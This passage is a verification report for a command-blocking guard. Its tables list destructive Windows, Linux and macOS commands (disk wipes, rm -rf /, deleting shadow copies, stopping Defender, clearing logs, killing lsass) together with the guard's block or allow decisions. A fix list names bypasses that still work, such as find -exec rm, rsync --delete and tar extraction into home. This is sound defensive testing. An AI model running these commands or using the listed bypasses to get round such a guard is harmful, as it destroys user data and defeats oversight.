| 5 | path | `C:\Users\other\proj\main.py` | block | ALLOW | - | - | **CLOSED in 110l** | GAP (pre-existing, not 110i): Windows protects known folders, not another profile root |
| 6 | cmd | `del C:\Users\other\Documents\secret.txt` | block | BLOCK | DEF-USER-DATA | BLOCK-ALL | **PASS** |  |
| 7 | cmd | `del /s /q C:\Users\other\Documents` | block | BLOCK | DEF-USER-DATA | BLOCK-ALL | **PASS** |  |
| 8 | cmd | `rd /s /q C:\Users\other` | block | BLOCK | SHP-DEL-REC | BLOCK-ALL | **PASS** |  |
| 9 | cmd | `Remove-Item -Recurse -Force C:\Users\other` | block | BLOCK | SHP-DEL-REC | BLOCK-ALL | **PASS** |  |
| 10 | cmd | `del /s /q C:\Users\other\*` | block | BLOCK | SHP-DEL-REC | BLOCK-ALL | **PASS** |  |
| 11 | cmd | `copy C:\Users\other\file \\server\share\x` | block | BLOCK | DEF-UNC | BLOCK-ALL | **PASS** |  |
| 12 | cmd | `del C:\Windows\System32\config\SAM` | block | BLOCK | DEF-HIVES | BLOCK-ALL | **PASS** |  |
| 13 | cmd | `cmd /c del C:\Windows\System32\kernel32.dll` | block | BLOCK | DEF-SYS32 | BLOCK-ALL | **PASS** |  |
| 14 | cmd | `format C:` | block | BLOCK | SHP-DISK-FORMAT | BLOCK-ALL | **PASS** |  |
| 15 | cmd | `vssadmin delete shadows /all` | block | BLOCK | SHP-DISK-WIPE | BLOCK-ALL | **PASS** |  |
| 16 | cmd | `shutdown /s /t 0` | block | BLOCK | SHP-POWER | BLOCK-ALL | **PASS** |  |
| 17 | cmd | `bcdedit /set {default} recoveryenabled No` | block | BLOCK | SHP-BOOT | BLOCK-ALL | **PASS** |  |
| 18 | cmd | `takeown /f C:\Windows\System32 /r` | block | BLOCK | SHP-OWN | BLOCK-ALL | **PASS** |  |
| 19 | cmd | `reg delete HKLM\SAM /f` | block | BLOCK | SHP-REG-DEL | BLOCK-ALL | **PASS** |  |
| 20 | cmd | `sc stop WinDefend` | block | BLOCK | SHP-SVC-STOP | BLOCK-ALL | **PASS** |  |
| 21 | cmd | `wevtutil cl System` | block | BLOCK | SHP-LOG-CLR | BLOCK-ALL | **PASS** |  |
| 22 | cmd | `diskpart
select disk 0
clean` | block | BLOCK | SHP-DISK-FORMAT | BLOCK-ALL | **PASS** |  |
| 23 | cmd | `taskkill /f /im lsass*` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 24 | cmd | `Stop-Process -Name lsass*` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |

## Table 4 — old core cases from 110d, 110g, 110h (45 attempts, 0 FAIL)

Linux (11/11 block):

| # | Type | Attempt | Expected | Decision | Rule | Mode | Result | Note |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | cmd | `cd /; rm -rf *` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 2 | cmd | `rm -fr /` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 3 | cmd | `rm -rf /var/{log,lib}` | block | BLOCK | L-61 | BLOCK-ALL | **PASS** |  |
| 4 | cmd | `env sh /tmp/e.sh` | block | BLOCK | DEF-EVASION | BLOCK-ALL | **PASS** |  |
| 5 | cmd | `dd if=/dev/zero of=/dev/sda bs=1M` | block | BLOCK | SHR-01 | BLOCK-ALL | **PASS** |  |
| 6 | cmd | `echo x > /dev/sda` | block | BLOCK | L-23 | BLOCK-ALL | **PASS** |  |
| 7 | cmd | `cat /dev/sda > /tmp/img` | block | BLOCK | L-25 | BLOCK-ALL | **PASS** |  |
| 8 | cmd | `wipefs -a /dev/sdb` | block | BLOCK | SHR-01 | BLOCK-ALL | **PASS** |  |
| 9 | cmd | `mkfs.ext4 /dev/sdb1` | block | BLOCK | SHR-01 | BLOCK-ALL | **PASS** |  |
| 10 | cmd | `find / -delete` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 11 | cmd | `xargs rm -rf < /tmp/list` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |

macOS (14/14 block):

| # | Type | Attempt | Expected | Decision | Rule | Mode | Result | Note |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | cmd | `cd /; rm -rf *` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 2 | cmd | `rm -fr /` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 3 | cmd | `rm -rf /var/{log,lib}` | block | BLOCK | M-04 | BLOCK-ALL | **PASS** |  |
| 4 | cmd | `env sh /tmp/e.sh` | block | BLOCK | M-05 | BLOCK-ALL | **PASS** |  |
| 5 | cmd | `pkill -9 WindowServer` | block | BLOCK | M-15 | BLOCK-ALL | **PASS** |  |
| 6 | cmd | `pkill -9 -f launchd*` | block | BLOCK | M-15 | BLOCK-ALL | **PASS** |  |
| 7 | cmd | `killall -9 WindowServer` | block | BLOCK | M-15 | BLOCK-ALL | **PASS** |  |
| 8 | cmd | `dd if=/dev/zero of=/dev/disk2 bs=1M` | block | BLOCK | SHR-01 | BLOCK-ALL | **PASS** |  |
| 9 | cmd | `echo x > /dev/disk2` | block | BLOCK | M-31 | BLOCK-ALL | **PASS** |  |
| 10 | cmd | `wipefs -a /dev/disk2` | block | BLOCK | SHR-01 | BLOCK-ALL | **PASS** |  |
| 11 | cmd | `mkfs.ext4 /dev/disk2` | block | BLOCK | SHR-01 | BLOCK-ALL | **PASS** |  |
| 12 | cmd | `find / -delete` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 13 | cmd | `xargs rm -rf < /tmp/list` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |
| 14 | cmd | `rm -rf --no-preserve-root /` | block | BLOCK | SHR-02 | BLOCK-ALL | **PASS** |  |

Windows (20/20 block):

| # | Type | Attempt | Expected | Decision | Rule | Mode | Result | Note |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | cmd | `del /s /q C:\Windows\System32` | block | BLOCK | DEF-SYS32 | BLOCK-ALL | **PASS** |  |
| 2 | cmd | `wscript C:\Temp\x.vbs` | block | BLOCK | SHP-SHELL-HIDE | BLOCK-ALL | **PASS** |  |
| 3 | cmd | `cscript C:\Temp\x.js` | block | BLOCK | SHP-SHELL-HIDE | BLOCK-ALL | **PASS** |  |
| 4 | cmd | `mshta C:\Temp\x.hta` | block | BLOCK | SHP-SHELL-HIDE | BLOCK-ALL | **PASS** |  |
| 5 | cmd | `rundll32 C:\Temp\x.dll,Run` | block | BLOCK | SHP-SHELL-HIDE | BLOCK-ALL | **PASS** |  |
| 6 | cmd | `cmd /c wscript C:\Temp\x.vbs` | block | BLOCK | SHP-SHELL-HIDE | BLOCK-ALL | **PASS** |  |
| 7 | cmd | `powershell -Command wscript C:\Temp\x.vbs` | block | BLOCK | SHP-SHELL-HIDE | BLOCK-ALL | **PASS** |  |
| 8 | cmd | `taskkill /f /im lsass*` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 9 | cmd | `taskkill /F /IM lsass*` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 10 | cmd | `taskkill /f /im svchost*` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 11 | cmd | `Stop-Process -Name lsass*` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 12 | cmd | `kill 500` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 13 | cmd | `kill -9 lsass` | block | BLOCK | SHP-KILL-SYS | BLOCK-ALL | **PASS** |  |
| 14 | cmd | `copy x \\.\PhysicalDrive0` | block | BLOCK | DEF-GLOBALROOT | BLOCK-ALL | **PASS** |  |
| 15 | cmd | `echo x > \\.\PhysicalDrive0` | block | BLOCK | DEF-GLOBALROOT | BLOCK-ALL | **PASS** |  |
| 16 | path | `\\.\PhysicalDrive0` | block | BLOCK | DEF-GLOBALROOT | BLOCK-ALL | **PASS** |  |
| 17 | cmd | `diskpart clean` | block | BLOCK | SHP-DISK-FORMAT | BLOCK-ALL | **PASS** |  |
| 18 | cmd | `diskpart
select disk 0
clean` | block | BLOCK | SHP-DISK-FORMAT | BLOCK-ALL | **PASS** |  |
| 19 | cmd | `format C:` | block | BLOCK | SHP-DISK-FORMAT | BLOCK-ALL | **PASS** |  |
| 20 | cmd | `shutdown /s /t 0` | block | BLOCK | SHP-POWER | BLOCK-ALL | **PASS** |  |

## Table 5 — safe project work

Linux (17 checks, 0 FAIL):

| # | Type | Attempt | Expected | Decision | Rule | Mode | Result | Note |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | cmd | `mkdir -p /home/tester/proj` | allow | ALLOW | - | - | **PASS** |  |
| 2 | cmd | `touch /home/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 3 | cmd | `echo "print('hi')" > /home/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 4 | cmd | `cat /home/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 5 | cmd | `sed -i 's/hi/hello/' /home/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 6 | cmd | `cd /home/tester/proj && python3 -m pytest` | allow | ALLOW | - | - | **PASS** |  |
| 7 | cmd | `python3 -m pytest /home/tester/proj` | allow | ALLOW | - | - | **PASS** |  |
| 8 | cmd | `touch /home/tester/proj/tmp.txt` | allow | ALLOW | - | - | **PASS** |  |
| 9 | cmd | `rm /home/tester/proj/tmp.txt` | allow | ALLOW | - | - | **PASS** |  |
| 10 | cmd | `rm -f /home/tester/proj/tmp.txt` | allow | ALLOW | - | - | **PASS** |  |
| 11 | cmd | `git -C /home/tester/proj add .` | allow | ALLOW | - | - | **PASS** |  |
| 12 | cmd | `git -C /home/tester/proj commit -m "test"` | allow | ALLOW | - | - | **PASS** |  |
| 13 | cmd | `git -C /home/tester/proj status` | allow | ALLOW | - | - | **PASS** |  |
| 14 | cmd | `sudo apt install -y jq` | allow | ALLOW | - | - | **PASS** |  |
| 15 | cmd | `sudo apt-get install -y jq` | allow | ALLOW | - | - | **PASS** |  |
| 16 | path | `/home/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 17 | path | `/home/tester/proj` | allow | ALLOW | - | - | **PASS** |  |

macOS (17 checks, 0 FAIL):

| # | Type | Attempt | Expected | Decision | Rule | Mode | Result | Note |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | cmd | `mkdir -p /Users/tester/proj` | allow | ALLOW | - | - | **PASS** |  |
| 2 | cmd | `touch /Users/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 3 | cmd | `echo "print('hi')" > /Users/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 4 | cmd | `cat /Users/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 5 | cmd | `sed -i '' 's/hi/hello/' /Users/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 6 | cmd | `cd /Users/tester/proj && python3 -m pytest` | allow | ALLOW | - | - | **PASS** |  |
| 7 | cmd | `python3 -m pytest /Users/tester/proj` | allow | ALLOW | - | - | **PASS** |  |
| 8 | cmd | `touch /Users/tester/proj/tmp.txt` | allow | ALLOW | - | - | **PASS** |  |
| 9 | cmd | `rm /Users/tester/proj/tmp.txt` | allow | ALLOW | - | - | **PASS** |  |
| 10 | cmd | `rm -f /Users/tester/proj/tmp.txt` | allow | ALLOW | - | - | **PASS** |  |
| 11 | cmd | `git -C /Users/tester/proj add .` | allow | ALLOW | - | - | **PASS** |  |
| 12 | cmd | `git -C /Users/tester/proj commit -m "test"` | allow | ALLOW | - | - | **PASS** |  |
| 13 | cmd | `git -C /Users/tester/proj status` | allow | ALLOW | - | - | **PASS** |  |
| 14 | cmd | `brew install jq` | allow | ALLOW | - | - | **PASS** |  |
| 15 | cmd | `brew upgrade jq` | allow | ALLOW | - | - | **PASS** |  |
| 16 | path | `/Users/tester/proj/main.py` | allow | ALLOW | - | - | **PASS** |  |
| 17 | path | `/Users/tester/proj` | allow | ALLOW | - | - | **PASS** |  |

All ordinary project steps pass on both POSIX systems in the guard: create file,
edit, run the test suite, delete a temp file inside the project, `git add`/`commit`,
and install a package from the official repo (`sudo apt install -y jq` /
`sudo apt-get install -y jq` on Linux, `brew install jq` / `brew upgrade jq` on macOS).
This checks the guard only; no real Linux or macOS install was run.

## Table 6 — extra Linux process-kill probes (not from 110d/110g/110h)

| # | Type | Attempt | Expected | Decision | Rule | Mode | Result | Note |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | cmd | `pkill -9 sshd` | block | ALLOW | - | - | **CLOSED in 110l** |  |
| 2 | cmd | `pkill -9 -f systemd*` | block | ALLOW | - | - | **CLOSED in 110l** |  |
| 3 | cmd | `killall -9 sshd` | block | ALLOW | - | - | **CLOSED in 110l** |  |
| 4 | cmd | `pkill -9 firewalld` | block | ALLOW | - | - | **CLOSED in 110l** |  |

## Additional probes and limits of this host

- **Symlinks / inode checks not executed here.** `_path_candidates` adds
  `os.path.realpath` only when `os.name != "nt"`, so the Windows host skips that branch.
  Code read: a link that exists, or whose final component is a link, resolves to its
  target and is matched by path rules; `_inode_hits` also compares `(dev, ino)` on
  POSIX. **Code-review gap:** the branch resolves a path only when
  `os.path.exists(p) or os.path.islink(p)`. A new file under a symlinked directory into
  a protected tree (`echo x > ~/proj/link-to-etc/newfile`) does not exist yet and its
  final part is not a link, so no `realpath` candidate is added and the write would
  pass on a real POSIX host. The guard should call `os.path.realpath` unconditionally
  (it resolves existing directory components) or resolve the parent directory.
- **No real Linux/macOS host.** All POSIX checks ran with `os_name` passed in on
  Windows. Rule logic, tokenising, wrapping and brace/variable expansion are host
  independent; filesystem realpath/inode behaviour is not verified here.
- Existing `110h` checks that run a real project script pass; the 110i test for
  `python3 .../proj/main.py` still accepts `DEF-EVASION` on this host only because the
  script file does not exist at `/home/tester` on Windows.

## Exact-string and test-coverage notes

- `SHR-04` contains the literal English placeholders `pkill security service` and
  `kill security service`. No real command matches them; Linux `pkill -9 sshd`,
  `pkill -9 -f systemd*`, `killall -9 sshd`, `pkill -9 firewalld` are all ALLOW
  (Table 6). macOS blocks the same shapes through `M-15` (`pkill -9`, `killall -9 ...`).
- `L-34`/`M-47` match `find / ...` and `find ~ -delete` as exact tokens, but not
  `find ~ -exec rm ...`; the commands are allowed although they delete the whole home.
- `rm` has structural handling in `_rm_hits`, which is why the `rm` brace/variable/glob
  and `find ~ -delete` cases hold. The same structural handling is missing for
  `rsync --delete`, `tar -C ~ -x`, `mv ~` and `find -exec rm`.
- `rsync` and `tar` early probes using `/tmp` as a source were masked on macOS by
  `M-05` (`/tmp/**`); the table uses paths inside the home so the home target is the
  only trigger.
- The 110i tests for macOS sensitive paths use single-token paths (or quoted/escaped
  paths); the unquoted-space variants were never tested and degrade from `M-23`/`M-28`
  BLOCK-ALL to `M-20`/`M-21` WARN. Escaped-space variants do block `M-23`/`M-28`, so
  the rule itself works.
- Windows `C:\Users\other\proj\main.py` is allowed because the Windows list
  protects known folders (`Documents`, `Desktop`, `AppData`, ...), not every other
  profile root. 110d called `C:\Users\Alice\project\main.py` safe, so this is
  pre-existing and not a 110i change.

## Severity-ordered fix list

1. **High — `find ~ -exec rm` / `find ~ -execdir rm` is allowed on Linux and macOS**
   (`find ~ -exec rm -rf {} +` and `... \;`). It removes the whole home tree.
   Fix: when `find` targets the home root or a protected tree and uses `-exec`/`-execdir`
   with a destructive command (`rm`, `shred`, `mv`, `unlink`), raise `SHR-02`. Add
   tests for `+` and `\;` forms on both POSIX OS.
2. **High — `rsync --delete` into the home root is allowed on Linux and macOS**
   (`rsync -a --delete SRC ~/`, `... /home/tester/`, `... /Users/tester/`). Fix: treat
   `rsync` with `--delete*` and a destination equal to `/`, a top-level directory, or
   the current home as `SHR-02`. Add both OS tests.
3. **High — `tar` extraction into the home root is allowed on Linux and macOS**
   (`tar -C ~ -xf evil.tar`, `tar -xf ... -C ~`). It overwrites files across the home
   tree. Fix: block `tar -x...` when `-C`/`--directory` is the home root, `/`, or a
   protected tree (`SHR-02`/`L-33`/`M-46`).
4. **High — `mv ~ DEST` and `mv /home/tester DEST` / `mv /Users/tester DEST` allowed
   on both POSIX systems.** Moving the home root removes it from its path and can
   break the session. Fix: treat the home root, `/home`, `/Users`, and top-level trees
   as protected sources for `mv` too (`SHR-02`).
5. **High/Medium — Linux `/root/**` has no path protection.** `ls /root`,
   `cat /root/.ssh/id_rsa`, `rm -rf /root/.ssh`, `rm -rf /root/proj` are allowed;
   only the exact command `rm -rf /root` (`L-33`) and `~root` expansion
   (`DEF-EVASION`) are blocked. Fix: add `/root/**` to `L-50` (WARN) and `/root/.ssh/**`,
   `/root/.aws/**`, `/root/.config/gh/**` to `L-21`/`L-51`-style BLOCK-ALL rules, or add
   a dedicated `/root/**` BLOCK-ALL entry.
6. **Medium — macOS unquoted paths with spaces bypass BLOCK-ALL sensitive rules.**
   `cat ~/Library/Application Support/...` returns WARN `M-20` instead of BLOCK
   `M-23`; `rm -rf ~/Library/Mobile Documents` returns WARN `M-21` instead of BLOCK
   `M-28`. It still needs confirmation, so it is not silent, but the mode is weaker
   than the rule promises. Fix: reconstruct unquoted path tokens that contain spaces
   (try joining adjacent path-like tokens) before path-rule matching.
7. **Medium — POSIX symlink resolution misses new files under a symlinked directory**
   (code read; not executable on this Windows host). `_path_candidates` calls
   `realpath` only when `exists(p)` or `islink(p)`; a new path inside a symlink to a
   protected tree is not resolved. Fix: always add `os.path.realpath(norm)` (and the
   parent directory's realpath) on POSIX when the written path contains a link, and
   add a real-POSIX test.
8. **Medium — Linux has no wildcard process-kill rule.** `pkill -9 sshd`,
   `pkill -9 -f systemd*`, `killall -9 sshd`, `pkill -9 firewalld` are allowed;
   `SHR-04` only matches the literal phrase `pkill security service` (and
   `kill security service`), which is not a real command. Pre-existing, not a 110i
   regression, but it is a core-case category. Fix: add a Linux rule like macOS
   `M-15` for `pkill -9`, `killall -9`, and kills of sshd/systemd/network/firewall/
   audit/security processes.
9. **Low — Windows other-user profile root is not protected**
   (`C:\Users\other\proj\main.py` allowed; known folders under it block). Pre-existing
   Windows design; 110i made no Windows change. Decide whether every other profile
   root should block, or keep the known-folder design and document it.
10. **Low — exact-string test coverage.** Add regression tests for items 1–8 with fresh
    variants, not only the exact report strings. Keep the current 236 checks as they
    are; they pass.

## Verification run

- `python scripts/do_not_touch_test.py` — **236/236 checks passed**.
- `python .tmp_110j_verify.py` (read-only harness, deleted after the run) —
  Linux 100 attempts/14 FAIL, macOS 112 attempts/12 FAIL,
  Windows 24 attempts/1 FAIL, core 45/45 block,
  safe work 17/17 on each POSIX OS.
- No real Linux or macOS host was used; no destructive command was run.

Local commit by MrBubba: `110j: guard home verification`. Not pushed.
